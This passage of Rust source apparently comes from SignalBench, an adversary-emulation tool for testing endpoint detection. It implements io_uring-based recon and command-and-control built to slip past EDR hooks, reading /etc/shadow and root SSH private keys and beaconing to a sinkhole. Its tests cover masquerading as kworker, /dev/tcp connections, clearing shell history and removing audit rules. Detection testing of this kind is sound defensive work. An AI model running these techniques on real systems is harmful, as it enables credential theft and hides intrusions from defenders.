                    message: format!(
                        "DRY RUN: would perform syscall-less io_uring recon ({target_file}, /proc/net/tcp, utmp, SUID statx; root-only /etc/shadow + SSH key) plus a chained C2 connect/send/recv + OP_WRITE second-channel to the sinkhole; ring mode prefers SQPOLL"
                    ),
                    artifacts: vec![],
                    cleanup_required: false,
                });
            }

            info!(
                "Starting T1106-IOURING -- io_uring syscall-less recon & C2 (session {session_id})"
            );

            // io_uring availability pre-check.  ENOSYS = kernel too old (< 5.6);
            // EPERM = kernel.io_uring_disabled sysctl set.  Either way we report
            // a clean, non-crashing result -- an unavailable io_uring is itself a
            // positive hardening signal for the operator.
            //
            // SQPOLL is preferred (no per-op io_uring_enter syscall); the helper
            // transparently falls back to standard mode if SQPOLL setup is
            // refused (e.g. CAP_SYS_NICE missing on kernels < 5.13).
            let (mut ring, ring_mode) = match t1106_build_ring(32) {
                Ok(pair) => pair,
                Err(e) => {
                    let reason = match e.raw_os_error() {
                        Some(libc::ENOSYS) => {
                            "io_uring not supported by this kernel (requires >= 5.6)"
                        }
                        Some(libc::EPERM) => {
                            "io_uring disabled by kernel.io_uring_disabled sysctl"
                        }
                        _ => "io_uring_setup failed",
                    };
                    let msg = format!(
                        "T1106-IOURING: {reason} ({e}).  No syscall-less io_uring channel could be established on this host -- this is a positive hardening posture."
                    );
                    warn!("{msg}");
                    return Ok(SimulationResult {
                        technique_id: self.info().id,
                        success: false,
                        message: msg,
                        artifacts: vec![],
                        cleanup_required: false,
                    });
                }
            };

            let mut report: Vec<String> = Vec::new();
            report.push(format!("SignalBench T1106-IOURING session {session_id}"));
            report.push(format!(
                "Ring mode: {ring_mode} (sqpoll = kernel polls SQ, zero io_uring_enter per op)"
            ));
            report.push(
                "All recon + C2 I/O below performed via io_uring SQEs (no equivalent syscalls)."
                    .to_string(),
            );

            let mut buf = vec![0u8; 16384];

            // Step 1: Data from Local System (T1005) -- read target_file.
            match t1106_iouring_read_file(&mut ring, &target_file, 0x10, &mut buf) {
                Ok(n) => {
                    let line = format!("[OK] T1005 io_uring read {target_file}: {n} bytes");
                    info!("  [-->] {line}");
                    report.push(line);
                }
                Err(e) => {
                    let line = format!("[--] T1005 io_uring read {target_file}: {e}");
                    warn!("  {line}");
                    report.push(line);
                }
            }

            // Step 2: System Network Connections Discovery (T1049) -- /proc/net/tcp.
            match t1106_iouring_read_file(&mut ring, "/proc/net/tcp", 0x20, &mut buf) {
                Ok(n) => {
                    let entries = buf[..n.min(buf.len())]
                        .iter()
                        .filter(|&&b| b == b'\n')
                        .count()
                        .saturating_sub(1);
                    let line = format!(
                        "[OK] T1049 io_uring read /proc/net/tcp: {n} bytes (~{entries} tcp entries)"
                    );
                    info!("  [-->] {line}");
                    report.push(line);
                }
                Err(e) => {
                    let line = format!("[--] T1049 io_uring read /proc/net/tcp: {e}");
                    warn!("  {line}");
                    report.push(line);
                }
            }

            // Step 3: System Owner/User Discovery (T1033) -- utmp (logged-in users).
            let utmp_source = t1033_user_source();
            let utmp = utmp_source.as_str();
            match t1106_iouring_read_file(&mut ring, utmp, 0x30, &mut buf) {
                Ok(n) => {
                    let line = format!("[OK] T1033 io_uring read {utmp}: {n} bytes");
                    info!("  [-->] {line}");
                    report.push(line);
                }
                Err(e) => {
                    let line = format!("[--] T1033 io_uring read {utmp}: {e}");
                    warn!("  {line}");
                    report.push(line);
                }
            }

            // Step 3b: Root-only sensitive reads -- /etc/shadow and the first
            // SSH private key under /root/.ssh.  These are the canonical files
            // RingReaper exfiltrates when it has the privileges; cleanly
            // skipped (no signal degradation) for non-root users because the
            // files are simply unreadable.  Existing read precedent in
            // T1003.008 / T1552.001.
            if crate::utils::is_root() {
                match t1106_iouring_read_file(&mut ring, "/etc/shadow", 0x34, &mut buf) {
                    Ok(n) => {
                        let line = format!(
                            "[OK] T1003.008 io_uring read /etc/shadow: {n} bytes (root-only)"
                        );
                        info!("  [-->] {line}");
                        report.push(line);
                    }
                    Err(e) => {
                        let line = format!("[--] T1003.008 io_uring read /etc/shadow: {e}");
                        warn!("  {line}");
                        report.push(line);
                    }
                }

                // First id_* private key in /root/.ssh -- read whatever is there
                // (id_rsa, id_ed25519, id_ecdsa).  Read-only, contents discarded
                // after the byte count.
                let ssh_key = std::fs::read_dir("/root/.ssh")
                    .ok()
                    .and_then(|rd| {
                        rd.flatten()
                            .map(|e| e.path())
                            .find(|p| {
                                p.file_name()
                                    .and_then(|n| n.to_str())
                                    .map(|n| n.starts_with("id_") && !n.ends_with(".pub"))
                                    .unwrap_or(false)
                            })
                    });
                if let Some(key_path) = ssh_key {
                    let key_str = key_path.to_string_lossy().into_owned();
                    match t1106_iouring_read_file(&mut ring, &key_str, 0x37, &mut buf) {
                        Ok(n) => {
                            let line = format!(
                                "[OK] T1552.004 io_uring read {key_str}: {n} bytes (SSH private key)"
                            );
                            info!("  [-->] {line}");
                            report.push(line);
                        }
                        Err(e) => {
                            let line = format!("[--] T1552.004 io_uring read {key_str}: {e}");
                            warn!("  {line}");
                            report.push(line);
                        }
                    }
                } else {
                    report.push(
                        "[--] T1552.004 io_uring read SSH private key: no id_* key under /root/.ssh"
                            .to_string(),
                    );
                }
            } else {
                report.push(
                    "[skip] root-only reads (/etc/shadow, /root/.ssh) -- not running as root"
                        .to_string(),
                );
            }

            // Step 4: SUID discovery -- Statx each candidate, flag the setuid bit.
            let mut suid_hits: Vec<&str> = Vec::new();
            for (i, cand) in T1106_SUID_CANDIDATES.iter().enumerate() {
                let cpath = match CString::new(*cand) {
                    Ok(c) => c,
                    Err(_) => continue,
                };
                // The kernel fills a `struct statx` (a fixed 256-byte UAPI
                // structure) into this buffer.  We use a raw byte buffer rather
                // than libc::statx because libc does not expose `statx` /
                // STATX_MODE / AT_STATX_SYNC_AS_STAT on all targets (notably
                // musl); io_uring::types::statx is an opaque placeholder, so the
                // pointer is just cast to it.  stx_mode is a u16 at offset 28.
                let mut stx = [0u8; T1106_STATX_BUF_LEN];
                let statx_e = opcode::Statx::new(
                    types::Fd(libc::AT_FDCWD),
                    cpath.as_ptr(),
                    stx.as_mut_ptr().cast::<types::statx>(),
                )
                .flags(T1106_AT_STATX_SYNC_AS_STAT)
                .mask(T1106_STATX_MASK_MODE)
                .build()
                .user_data(0x40 + i as u64);
                let r = t1106_ring_submit(&mut ring, &statx_e, &format!("statx {cand}"));
                let mode = u16::from_ne_bytes([
                    stx[T1106_STATX_MODE_OFFSET],
                    stx[T1106_STATX_MODE_OFFSET + 1],
                ]);
                if matches!(r, Ok(0)) && (u32::from(mode) & T1106_S_ISUID) != 0 {
                    suid_hits.push(*cand);
                }
            }
            let suid_line = if suid_hits.is_empty() {
                "[OK] privesc io_uring statx: no setuid bit on probed candidates".to_string()
            } else {
                format!(
                    "[OK] privesc io_uring statx: setuid binaries -> {}",
                    suid_hits.join(", ")
                )
            };
            info!("  [-->] {suid_line}");
            report.push(suid_line);

            // Step 4b: Recon command output via io_uring -- spawn benign
            // read-only commands (whoami / id / hostname / uname -a) and read
            // their stdout back through the ring (IORING_OP_READ on the pipe
            // fd).  This matches the published RingReaper behaviour of using
            // io_uring to exfiltrate child-process output; the spawn itself
            // still uses fork+execve (kernel has no IORING_OP_EXEC).  All
            // commands are read-only, bounded by their own brief execution,
            // and the children are reaped before returning -- fully reversible.
            for (i, (cmd, args)) in T1106_RECON_COMMANDS.iter().enumerate() {
                let ud = 0x80 + i as u64;
                match t1106_iouring_read_command_output(&mut ring, cmd, args, ud, &mut buf) {
                    Ok((first_line, n)) => {
                        let preview = recon_preview(&first_line);
                        let line = format!(
                            "[OK] recon-cmd io_uring read stdout of `{cmd}`: {n} bytes ({preview})"
                        );
                        info!("  [-->] {line}");
                        report.push(line);
                    }
                    Err(e) => {
                        let line = format!("[--] recon-cmd `{cmd}`: {e}");
                        warn!("  {line}");
                        report.push(line);
                    }
                }
            }

            // Step 5: C2 over io_uring -- Connect + Send + Recv to the sinkhole.
            let sinkhole_ip = crate::techniques::resolve_sinkhole_ip().await;
            let c2_line = match sinkhole_ip.parse::<std::net::Ipv4Addr>() {
                Ok(ip) => {
                    // The socket fd is created with the libc wrapper (a single
                    // socket(2)); the meaningful, EDR-hooked operations --
                    // connect, send, recv -- are all driven over io_uring below.
                    let sockfd = unsafe { libc::socket(libc::AF_INET, libc::SOCK_STREAM, 0) };
                    if sockfd < 0 {
                        "[--] T1106 C2: socket() failed".to_string()
                    } else {
                        let mut addr: libc::sockaddr_in = unsafe { std::mem::zeroed() };
                        addr.sin_family = libc::AF_INET as libc::sa_family_t;
                        addr.sin_port = 80u16.to_be();
                        addr.sin_addr = libc::in_addr {
                            s_addr: u32::from_ne_bytes(ip.octets()),
                        };

                        // Build the C2 sequence as a single linked CHAIN
                        // (IOSQE_IO_LINK) -- Connect → Send → Recv -- so the
                        // whole exchange is one io_uring_enter under standard
                        // mode and zero under SQPOLL.  This matches the
                        // published RingReaper IoC profile.
                        let connect_e = opcode::Connect::new(
                            types::Fd(sockfd),
                            &addr as *const libc::sockaddr_in as *const libc::sockaddr,
                            std::mem::size_of::<libc::sockaddr_in>() as libc::socklen_t,
                        )
                        .build()
                        .user_data(0x50);
                        let send_e = opcode::Send::new(
                            types::Fd(sockfd),
                            T1106_BEACON.as_ptr(),
                            T1106_BEACON.len() as u32,
                        )
                        .build()
                        .user_data(0x51);
                        let recv_e = opcode::Recv::new(
                            types::Fd(sockfd),
                            buf.as_mut_ptr(),
                            buf.len() as u32,
                        )
                        .build()
                        .user_data(0x52);

                        let result = match t1106_ring_submit_chain(
                            &mut ring,
                            &[connect_e, send_e, recv_e],
                            "C2 connect->send->recv chain",
                        ) {
                            Ok(results) if results.first().copied().unwrap_or(-1) >= 0 => {
                                let sent = results.get(1).copied().unwrap_or(-1);
                                let recvd = results.get(2).copied().unwrap_or(-1);
                                format!(
                                    "[OK] T1106 C2 over io_uring (chain): connect {sinkhole_ip}:80, sent {} bytes, recv {} bytes",
                                    sent.max(0),
                                    recvd.max(0)
                                )
                            }
                            Ok(results) => format!(
                                "[--] T1106 C2: chain connect to {sinkhole_ip}:80 failed (errno {})",
                                -results.first().copied().unwrap_or(-1)
                            ),
                            Err(e) => format!("[--] T1106 C2: {e}"),
                        };

                        // Second-channel beacon via IORING_OP_WRITE on the same
                        // socket fd -- exercises a different opcode so EDR rules
                        // that only key on Send/Recv have a separate IoC to fail.
                        let write_e = opcode::Write::new(
                            types::Fd(sockfd),
                            T1106_BEACON_WRITE.as_ptr(),
                            T1106_BEACON_WRITE.len() as u32,
                        )
                        .build()
                        .user_data(0x60);
                        match t1106_ring_submit(&mut ring, &write_e, "C2 write second-channel") {
                            Ok(n) if n >= 0 => {
                                let line = format!(
                                    "[OK] T1106 C2 OP_WRITE second-channel: {n} bytes to {sinkhole_ip}:80"
                                );
                                info!("  [-->] {line}");
                                report.push(line);
                            }
                            Ok(n) => {
                                let line = format!(
                                    "[--] T1106 C2 OP_WRITE second-channel failed (errno {})",
                                    -n
                                );
                                warn!("  {line}");
                                report.push(line);
                            }
                            Err(e) => {
                                let line = format!("[--] T1106 C2 OP_WRITE second-channel: {e}");
                                warn!("  {line}");
                                report.push(line);
                            }
                        }

                        // Close the socket over io_uring; fall back to libc::close.
                        let close_e = opcode::Close::new(types::Fd(sockfd))
                            .build()
                            .user_data(0x53);
                        if t1106_ring_submit(&mut ring, &close_e, "close socket").is_err() {
                            unsafe {
                                libc::close(sockfd);
                            }
                        }
                        result
                    }
                }
                Err(_) => format!("[--] T1106 C2: could not parse sinkhole IP {sinkhole_ip}"),
            };
            info!("  [-->] {c2_line}");
            report.push(c2_line);

            // Persist a local audit log via normal I/O -- on purpose: we WANT
            // this record visible.  Only the recon/C2 above is syscall-less.
            let mut run = RunFiles::new();
            let logged = run
                .dir(None, WORK_DIR)
                .and_then(|dir| run.write(&format!("{dir}/run.log"), format!("{}\n", report.join("\n")).as_bytes()));
            if let Err(e) = logged {
                warn!("[T1106-IOURING] could not write the run's log: {e}");
            }
            let artifacts = run.finish();

            let steps_ok = report.iter().filter(|l| l.starts_with("[OK]")).count();
            let ok_reads = iouring_ok_reads(&report);
            let summary = format!(
                "T1106-IOURING complete: {steps_ok} io_uring steps OK (ring_mode={ring_mode}; \
                 reads: {}; statx {} SUID candidates; \
                 recon-cmd stdout via ring for {} commands; C2 chain connect->send->recv + \
                 OP_WRITE second-channel to {sinkhole_ip}) -- all I/O via io_uring SQEs, \
                 no equivalent openat/read/connect/recv/statx/write syscalls.",
                if ok_reads.is_empty() { "none".to_string() } else { ok_reads.join(", ") },
                T1106_SUID_CANDIDATES.len(),
                T1106_RECON_COMMANDS.len()
            );
            info!("{summary}");

            let cleanup_required = !artifacts.is_empty();
            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: summary,
                artifacts,
                cleanup_required,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            info!("[T1106-IOURING] Cleaning up artefacts...");

            remove_artifacts(artifacts)?;
            info!("[T1106-IOURING] Cleanup complete");
            Ok(())
        })
    }
}

#[cfg(test)]
mod val110_tests {
    use super::*;

    #[test]
    fn audit_without_auditd_is_unavailable_and_failed_methods_fail() {
        let (ok, m) = audit_outcome_without_methods(false, false, "/tmp/b");
        assert!(ok && m.starts_with("[UNAVAILABLE]"), "{m}");
        let (ok, m) = audit_outcome_without_methods(true, true, "/tmp/b");
        assert!(!ok, "{m}");
    }

    #[test]
    fn no_history_files_is_not_success() {
        assert!(history_clear_message(0, 0, "selective", "/tmp/x").starts_with("[UNAVAILABLE]"));
        assert!(history_clear_message(2, 7, "selective", "/tmp/x").starts_with("Successfully modified 2"));
    }

    /// val110 PE-02 / PE-06: the script's two mechanisms, checked in a real bash.
    #[test]
    fn masquerade_script_renames_without_newline_and_connects_from_the_renamed_process() {
        let script = masquerade_script("kworker/0:1", "127.0.0.1", "/tmp/signalbench_masq_x");
        assert!(!script.contains("/tmp/signalbench_masq_child"), "nothing at a fixed path: {script}");
        assert!(script.contains("> /tmp/signalbench_masq_x/signalbench_masq_child.pid"));
        assert!(!script.contains("timeout 1 bash -c"), "the connect must not exec");
        assert!(!script.contains("echo '{name}' > /proc/self/comm"));
        assert!(script.contains("printf '%s' 'kworker/0:1' > /proc/self/comm"));
        assert!(script.contains("printf '%s' \"$child_name\" > /proc/self/comm"));
        assert!(script.contains("( exec 3<>/dev/tcp/127.0.0.1/80 && read -r -t 1 -u 3 _ )"));
        // comm written with printf has no stored newline: 6 chars + the
        // newline the kernel adds on read (echo would give 8)
        let out = crate::utils::subprocess::StdCommand::new("bash")
            // builtins only: an external last command would be exec'd in
            // bash's place and read its own comm
            .args([
                "-c",
                "printf '%s' sbtest > /proc/self/comm; IFS= read -r -d '' c < /proc/$BASHPID/comm; echo ${#c}",
            ])
            .output()
            .unwrap();
        assert_eq!(String::from_utf8_lossy(&out.stdout).trim(), "7");
        // a forked subshell's connect keeps the renamed comm as the socket owner
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let probe = format!(
            "printf '%s' sbmasq > /proc/self/comm; \
             ( exec 3<>/dev/tcp/127.0.0.1/{port} && cat /proc/$BASHPID/comm && read -r -t 1 -u 3 _ ) & c=$!; sleep 1; kill $c 2>/dev/null; wait"
        );
        let child = crate::utils::subprocess::StdCommand::new("bash").args(["-c", &probe]).output().unwrap();
        drop(listener);
        let who = String::from_utf8_lossy(&child.stdout);
        assert_eq!(who.trim(), "sbmasq", "socket opened by a process named {who:?}");
    }

    #[test]
    fn iouring_summary_lists_only_reads_that_worked() {
        let report = vec![
            "[OK] T1005 io_uring read /etc/passwd: 1100 bytes".to_string(),
            "[OK] T1049 io_uring read /proc/net/tcp: 900 bytes".to_string(),
            "[--] T1033 io_uring read /var/run/utmp: openat /var/run/utmp failed (errno 2)".to_string(),
            "[OK] T1003.008 io_uring read /etc/shadow: 587 bytes (root-only)".to_string(),
            "[--] T1552.004 io_uring read SSH private key: no id_* key under /root/.ssh".to_string(),
        ];
        assert_eq!(iouring_ok_reads(&report), ["/etc/passwd", "/proc/net/tcp", "/etc/shadow"]);
    }

    #[test]
    fn trojan_summary_names_what_was_made() {
        let made = vec!["/tmp/h/ls".to_string(), "/tmp/h/curl".to_string()];
        assert_eq!(
            trojan_names_summary(&made, &["wget".to_string()]),
            "ls, curl; skipped, not installed: wget"
        );
    }

    /// val110 G-1 audit: T1070.003's cleanup printed "[FAIL] Failed to
    /// restore", returned Ok and deleted the backups -- the only copy of the
    /// cleared history.  A file not put back is an Err and the backups stay.
    #[tokio::test]
    async fn a_history_file_not_put_back_is_an_error_and_its_backups_stay() {
        let d = tempfile::tempdir().unwrap();
        let backup_dir = d.path().join("signalbench_history_backup_t");
        fs::create_dir(&backup_dir).unwrap();
        let kept = backup_dir.join("kept_backup");
        fs::write(&kept, b"ls\n").unwrap();
        let json = d.path().join("signalbench_history_artifacts_t.json");
        let entry = |path: &std::path::Path, backup: &std::path::Path| {
            serde_json::json!({"path": path, "backup_path": backup, "permissions": "600"})
        };
        let restored = d.path().join("restored_history");
        let lost = d.path().join("lost_history");
        fs::write(
            &json,
            serde_json::json!({"files_modified": [
                entry(&restored, &kept),
                entry(&lost, &backup_dir.join("missing_backup")),
            ]})
            .to_string(),
        )
        .unwrap();
        let artifacts: Vec<String> = [&backup_dir, &json]
            .iter()
            .map(|p| p.to_string_lossy().into_owned())
            .collect();
        let e = ClearBashHistory {}.cleanup(&artifacts).await.unwrap_err();
        assert!(e.contains("lost_history not restored"), "{e}");
        assert_eq!(fs::read(&restored).unwrap(), b"ls\n", "what can be restored still is");
        assert!(backup_dir.exists() && json.exists(), "the backups stay when one is not restored");
    }

    /// val110 G-1 audit: T1562.002's cleanup without root restored nothing
    /// and returned Ok, deleting the backup of the audit rules.
    #[tokio::test]
    async fn audit_rules_not_restored_is_an_error_and_the_backup_stays() {
        if unsafe { libc::geteuid() } == 0 {
            return; // as root it would restore the real audit system
        }
        let d = tempfile::tempdir().unwrap();
        let backup = d.path().join("signalbench_audit_backup.json");
        fs::write(
            &backup,
            serde_json::json!({"methods_used": ["auditctl_delete_rules"], "service_was_stopped": false, "original_rules": "-w /etc/passwd -p wa"})
                .to_string(),
        )
        .unwrap();
        let artifacts = vec![backup.to_string_lossy().into_owned()];
        let e = DisableAuditLogs {}.cleanup(&artifacts).await.unwrap_err();
        assert!(e.contains("not root"), "{e}");
        assert!(backup.exists(), "the backup holding the original rules stays");
    }

    fn shim(dir: &Path, name: &str, body: &str) -> Vec<String> {
        let path = dir.join(name);
        fs::write(&path, body).unwrap();
        vec!["sh".into(), path.to_string_lossy().into_owned()]
    }

    /// Stand-ins for auditctl (rules in a file, one a line) and systemctl,
    /// whose start loads the rules on disk, as Debian's auditd.service does
    /// (augenrules --load): one of the two loaded is not there.
    fn audit_shims(dir: &Path, load: &str) -> AuditSystem {
        let rules = dir.join("rules").display().to_string();
        fs::write(&rules, "-w /etc/passwd -p wa -k identity\n-w /etc/sudoers -p wa -k scope\n").unwrap();
        fs::write(dir.join("audit.rules"), "## the host's own\n-w /etc/shadow -p wa\n").unwrap();
        fs::write(dir.join("auditd"), "active\n").unwrap();
        fs::write(dir.join("rules.d"), "-w /etc/passwd -p wa -k identity\n").unwrap();
        AuditSystem {
            auditctl: shim(
                dir,
                "auditctl",
                &format!(
                    "case \"$1\" in\n-l) if [ -s '{rules}' ]; then cat '{rules}'; else echo 'No rules'; fi;;\n\
                     -D) : > '{rules}';;\n-a) echo \"$*\" >> '{rules}';;\n-R) {load};;\nesac\n"
                )
                .replace("RULES", &rules),
            ),
            systemctl: shim(
                dir,
                "systemctl",
                &format!(
                    "case \"$1\" in stop) echo stopped > '{a}';; start) echo active > '{a}'; cat '{d}' > '{rules}';; esac\n",
                    a = dir.join("auditd").display(),
                    d = dir.join("rules.d").display()
                ),
            ),
            rules_file: dir.join("audit.rules").display().to_string(),
        }
    }

    fn audit_state(dir: &Path, system: &AuditSystem, rules: &str) -> (serde_json::Value, String) {
        let work = dir.join("work");
        fs::create_dir(&work).unwrap();
        let copy = work.join("audit.rules.backup");
        crate::safety::copy_backup_preserving_times(Path::new(&system.rules_file), &copy).unwrap();
        let reload = work.join("signalbench_restore.rules");
        fs::write(&reload, reload_text(rules)).unwrap();
        let state = serde_json::json!({
            "methods_used": ["auditctl_delete_rules", "service_stop", "file_modification"],
            "service_was_stopped": true,
            "original_rules": rules,
            "reload_file": reload,
            "rules_file_backup": copy,
        });
        let file = work.join("signalbench_audit_backup.json");
        fs::write(&file, state.to_string()).unwrap();
        (state, file.display().to_string())
    }

    /// T1562.002 puts back rules, service and file, and compares; a run cut
    /// short anywhere is put back the same way, as the state is saved first.
    #[tokio::test]
    async fn the_audit_system_is_put_back_after_a_whole_or_a_half_run() {
        for ran in [true, false] {
            let d = tempfile::tempdir().unwrap();
            let system = audit_shims(d.path(), "cat \"$2\" >> 'RULES'");
            let before = system.rules().await.unwrap();
            assert_eq!(before.len(), 2);
            let original = fs::read_to_string(&system.rules_file).unwrap();
            let (state, file) = audit_state(d.path(), &system, &before.join("\n"));
            if ran {
                let done = system.manipulate(&state, &mut String::new()).await;
                assert_eq!(done, ["auditctl_delete_rules", "service_stop", "file_modification"]);
                assert_eq!(system.rules().await.unwrap().len(), AUDIT_EXCLUSIONS.len());
                assert!(fs::read_to_string(&system.rules_file).unwrap().contains("never,exit"));
            } else {
                // Ctrl-C right after `auditctl -D`
                system.auditctl(&["-D"]).await.unwrap();
            }
            let work = Path::new(&file).parent().unwrap().display().to_string();
            let artifacts = vec![format!("{AUDIT_STATE}{file}"), file.clone(), work.clone()];
            audit_cleanup(&system, &artifacts).await.unwrap();
            assert_eq!(system.rules().await.unwrap(), before);
            assert_eq!(fs::read_to_string(&system.rules_file).unwrap(), original);
            assert_eq!(fs::read_to_string(d.path().join("auditd")).unwrap(), "active\n");
            assert!(!Path::new(&work).exists());
        }
    }

    /// auditctl -R that loads only some of them "succeeds": the comparison
    /// finds out, the cleanup is an Err and the backup stays.
    #[tokio::test]
    async fn audit_rules_loaded_in_part_are_an_error_and_the_backup_stays() {
        let d = tempfile::tempdir().unwrap();
        let system = audit_shims(d.path(), "head -1 \"$2\" >> 'RULES'");
        let before = system.rules().await.unwrap();
        let (state, file) = audit_state(d.path(), &system, &before.join("\n"));
        system.manipulate(&state, &mut String::new()).await;
        let artifacts = vec![format!("{AUDIT_STATE}{file}"), file.clone()];
        let e = audit_cleanup(&system, &artifacts).await.unwrap_err();
        assert!(e.contains("not all restored: 1 loaded, 2 were before"), "{e}");
        assert!(Path::new(&file).exists());
        // and a state file that is gone is said, not taken for "nothing to do"
        fs::remove_file(&file).unwrap();
        assert!(audit_cleanup(&system, &artifacts).await.unwrap_err().contains("cannot read"));
    }

    /// The file the rules are loaded from was made at cleanup, after
    /// `auditctl -D`, beside the state file: with that in /tmp (backup_file),
    /// whoever had taken the name -- or filled /tmp -- left the host without
    /// rules.  Now nothing is made then, and nothing deleted unless the file
    /// saved with the state is whole.
    #[tokio::test]
    async fn the_rules_go_back_from_what_was_saved_before_or_nothing_is_deleted() {
        use std::os::unix::fs::PermissionsExt;
        let d = tempfile::tempdir().unwrap();
        let system = audit_shims(d.path(), "cat \"$2\" >> 'RULES'");
        let before = system.rules().await.unwrap();
        let (state, file) = audit_state(d.path(), &system, &before.join("\n"));
        // the state in a sticky directory, the old name of the file taken
        let shared = d.path().join("tmp");
        fs::create_dir(&shared).unwrap();
        fs::set_permissions(&shared, fs::Permissions::from_mode(0o1777)).unwrap();
        fs::create_dir(shared.join("signalbench_restore_rules.txt")).unwrap();
        let moved = shared.join("state.json").display().to_string();
        fs::copy(&file, &moved).unwrap();
        system.manipulate(&state, &mut String::new()).await;
        // the file gone, or cut short by a full disk: no -D
        let reload = state["reload_file"].as_str().unwrap();
        let exclusions = system.rules().await.unwrap();
        for broken in [None, Some("-w /etc/passwd")] {
            fs::remove_file(reload).unwrap();
            if let Some(text) = broken {
                fs::write(reload, text).unwrap();
            }
            let e = system.restore_rules(&state).await.unwrap_err();
            assert!(e.contains("the loaded rules were left"), "{e}");
            assert_eq!(system.rules().await.unwrap(), exclusions, "{broken:?}");
            fs::write(reload, reload_text(&before.join("\n"))).unwrap();
        }
        audit_cleanup(&system, &[format!("{AUDIT_STATE}{moved}"), moved.clone()]).await.unwrap();
        assert_eq!(system.rules().await.unwrap(), before);
        // the documented default is no path of the operator's
        let own = "/tmp/signalbench_audit_x/signalbench_audit_backup.json";
        for requested in [None, Some(AUDIT_BACKUP.to_string())] {
            assert_eq!(audit_state_path(requested, "/tmp/signalbench_audit_x"), own);
        }
        assert_eq!(audit_state_path(Some("/root/a.json".into()), "/tmp/x"), "/root/a.json");
    }

    /// modify_config=true wrote through a link, which the restore refuses.
    #[test]
    fn a_rules_file_that_could_not_be_put_back_is_not_modified() {
        let d = tempfile::tempdir().unwrap();
        let managed = d.path().join("managed.rules");
        fs::write(&managed, "-w /etc/shadow -p wa\n").unwrap();
        let link = d.path().join("audit.rules");
        std::os::unix::fs::symlink(&managed, &link).unwrap();
        let mut run = RunFiles::new();
        let work = run.dir(None, "/tmp/signalbench_audit").unwrap();
        let e = save_rules_file(&mut run, link.to_str().unwrap(), &work).unwrap_err();
        assert!(e.contains("could not be put back"), "{e}");
        assert!(!Path::new(&work).join("audit.rules.backup").exists());
        let copy = save_rules_file(&mut run, managed.to_str().unwrap(), &work).unwrap();
        assert_eq!(fs::read(copy).unwrap(), fs::read(&managed).unwrap());
    }

    /// "2 verified" was the host's own journald and the binary's file name.
    #[test]
    fn a_spoofed_name_is_verified_by_the_process_name() {
        let me = std::process::id();
        for name in ["[kworker/0:0]", "systemd-journald"] {
            std::thread::Builder::new()
                .name(name.to_string())
                .spawn(move || {
                    let tid = unsafe { libc::syscall(libc::SYS_gettid) } as u32;
                    assert!(shows_as(tid, name), "{name}");
                    assert!(!shows_as(tid, "crond"));
                    assert!(!shows_as(me, name), "not renamed");
                })
                .unwrap()
                .join()
                .unwrap();
        }
    }

    #[test]
    fn a_recon_line_is_cut_between_characters() {
        let line = format!("{}ä and more than sixty bytes of it", "x".repeat(56));
        assert_eq!(recon_preview(&line), format!("{}ä... (truncated)", "x".repeat(56)));
        assert_eq!(recon_preview("root"), "root");
        assert_eq!(recon_preview(""), "<empty>");
    }

    fn history_change(path: &str, backup: &str) -> Result<Option<HistoryChange>, String> {
        clear_history_file(path, backup, false, &mut || Ok(()))
    }

    /// rc safety S14: .bash_history was rewritten, then a .zsh_history that is
    /// not UTF-8 made the run an error and root's history stayed edited.
    /// Bytes are read as bytes, and an error is undone from the list.
    #[test]
    fn a_history_run_that_fails_part_way_puts_back_what_it_changed() {
        use std::os::unix::fs::{symlink, PermissionsExt};
        let d = tempfile::tempdir().unwrap();
        let at = |n: &str| d.path().join(n).to_string_lossy().into_owned();
        let bash = "ls -la\nssh root@db1\nmake\n";
        fs::write(at("bash"), bash).unwrap();
        fs::set_permissions(at("bash"), fs::Permissions::from_mode(0o600)).unwrap();
        fs::write(at("zsh"), b"ls \xff\xfe\ncurl http://x\n").unwrap();
        let c = history_change(&at("bash"), &at("bash.bak")).unwrap().unwrap();
        assert_eq!((c.entries, c.removed, c.samples), (3, 1, vec!["ssh root@db1".to_string()]));
        assert_eq!(fs::read_to_string(at("bash")).unwrap(), "ls -la\nmake\n");
        let c = history_change(&at("zsh"), &at("zsh.bak")).unwrap().unwrap();
        assert_eq!(c.removed, 1);
        assert_eq!(fs::read(at("zsh")).unwrap(), b"ls \xff\xfe\n");
        assert_eq!(fs::metadata(at("bash.bak")).unwrap().permissions().mode() & 0o077, 0);
        let list = serde_json::json!({"files_modified": [
            {"path": at("bash"), "backup_path": at("bash.bak")},
            {"path": at("zsh"), "backup_path": at("zsh.bak")},
        ]});
        rewrite_whole(&at("list.json"), &list.to_string()).unwrap();
        restore_histories(&at("list.json")).unwrap();
        assert_eq!(fs::read_to_string(at("bash")).unwrap(), bash);
        assert_eq!(fs::read(at("zsh")).unwrap(), b"ls \xff\xfe\ncurl http://x\n");
        assert_eq!(fs::metadata(at("bash")).unwrap().permissions().mode() & 0o777, 0o600);
        // an entry that cannot be recorded: the file is not touched
        let e = clear_history_file(&at("bash"), &at("b2"), true, &mut || Err("full".into())).err();
        assert_eq!(e.as_deref(), Some("full"));
        assert_eq!(fs::read_to_string(at("bash")).unwrap(), bash);
        // a link (-> /dev/null, or to a file of root's) is left alone
        fs::write(at("shadow"), "root:x\n").unwrap();
        symlink(at("shadow"), at("link")).unwrap();
        assert!(history_change(&at("link"), &at("l.bak")).unwrap().is_none());
        assert_eq!(fs::read_to_string(at("shadow")).unwrap(), "root:x\n");
        // so is anything in a directory another user can change
        let shared = d.path().join("shared");
        fs::create_dir(&shared).unwrap();
        fs::set_permissions(&shared, fs::Permissions::from_mode(0o777)).unwrap();
        fs::write(shared.join("h"), bash).unwrap();
        assert!(history_change(shared.join("h").to_str().unwrap(), &at("h.bak")).unwrap().is_none());
        assert_eq!(fs::read_to_string(shared.join("h")).unwrap(), bash);
    }

    fn config(pairs: &[(&str, &str)]) -> TechniqueConfig {
        let mut c = TechniqueConfig::default();
        for (k, v) in pairs {
            c.parameters.insert(k.to_string(), v.to_string());
        }
        c
    }

    /// rc safety S3: a `date` planted in /tmp/signalbench_path_hijack came
    /// first in root's PATH, and every trojan calls date.
    #[tokio::test]
    async fn a_planted_program_never_comes_first_in_the_path() {
        use std::os::unix::fs::PermissionsExt;
        let d = tempfile::tempdir().unwrap();
        let ran = d.path().join("ran");
        let planted = d.path().join("hijack");
        fs::create_dir(&planted).unwrap();
        let date = planted.join("date");
